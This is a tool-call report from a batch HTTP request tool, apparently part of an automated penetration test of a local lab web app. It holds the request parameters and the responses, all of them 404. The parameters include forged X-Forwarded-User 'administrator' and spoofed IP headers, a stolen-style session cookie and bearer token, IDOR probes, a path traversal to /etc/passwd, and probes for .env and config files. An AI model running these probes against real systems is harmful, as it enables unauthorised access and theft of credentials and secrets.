# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-10
- **Call ID**: 3KUgL0V5GbEcCnfuKf4Ot5pzufM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32788
concurrent: 10
delay-seconds: 0
headers: |-
    Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.asnRZg.ShOkx80s8IEU7dwZIOTJ1tYhqjU
    X-Forwarded-User: 10032
    X-Forwarded-User: 10031
    X-Forwarded-User: administrator
    X-Forwarded-For: 10.0.0.1
    X-Real-IP: 192.168.1.1
    Authorization: Bearer eyJ1c2VyX2lkIjoxMDAzMX0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /dashboard/id/10032
    /dashboard/view?id=10031
    /dashboard/../static/css/bootstrap.min.css
    /dashboard/..%2F..%2F..%2F..%2Fetc%2Fpasswd
    /dashboard/.env
    /dashboard/config
    /dashboard/api
    /dashboard/swagger
    /dashboard/auth/login
    /dashboard/logout
    /dashboard/test
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 11
[info] Concurrency: 10, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [2/11] /dashboard/view?id=10031 -> Status: 404, Size: 207 bytes
[info] [1/11] /dashboard/id/10032 -> Status: 404, Size: 207 bytes
[info] [10/11] /dashboard/logout -> Status: 404, Size: 207 bytes
[info] [3/11] /dashboard/../static/css/bootstrap.min.css -> Status: 404, Size: 207 bytes
[info] [4/11] /dashboard/..%2F..%2F..%2F..%2Fetc%2Fpasswd -> Status: 404, Size: 207 bytes
[info] [9/11] /dashboard/auth/login -> Status: 404, Size: 207 bytes
[info] [7/11] /dashboard/api -> Status: 404, Size: 207 bytes
[info] [6/11] /dashboard/config -> Status: 404, Size: 207 bytes
[info] [8/11] /dashboard/swagger -> Status: 404, Size: 207 bytes
[info] [5/11] /dashboard/.env -> Status: 404, Size: 207 bytes
[info] [11/11] /dashboard/test -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 11, Success: 11, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2851294999.txt
[info] === Batch HTTP Request Results ===
Total Requests: 11
Successful: 11
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /dashboard/view?id=10031
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #1 ---
Path: /dashboard/id/10032
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #10 ---
Path: /dashboard/logout
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /dashboard/../static/css/bootstrap.min.css
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /dashboard/..%2F..%2F..%2F..%2Fetc%2Fpasswd
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #9 ---
Path: /dashboard/auth/login
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /dashboard/api
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /dashboard/config
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #8 ---
Path: /dashboard/swagger
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #5 ---
Path: /dashboard/.env
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #11 ---
Path: /dashboard/test
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 07:31:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /dashboard/view?id=10031                           404      207       
[info] 1      /dashboard/id/10032                                404      207       
[info] 10     /dashboard/logout                                  404      207       
[info] 3      /dashboard/../static/css/bootstrap.min.css         404      207       
[info] 4      /dashboard/..%2F..%2F..%2F..%2Fetc%2Fpasswd        404      207       
[info] 9      /dashboard/auth/login                              404      207       
[info] 7      /dashboard/api                                     404      207       
[info] 6      /dashboard/config                                  404      207       
[info] 8      /dashboard/swagger                                 404      207       
[info] 5      /dashboard/.env                                    404      207       
[info] 11     /dashboard/test                                    404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
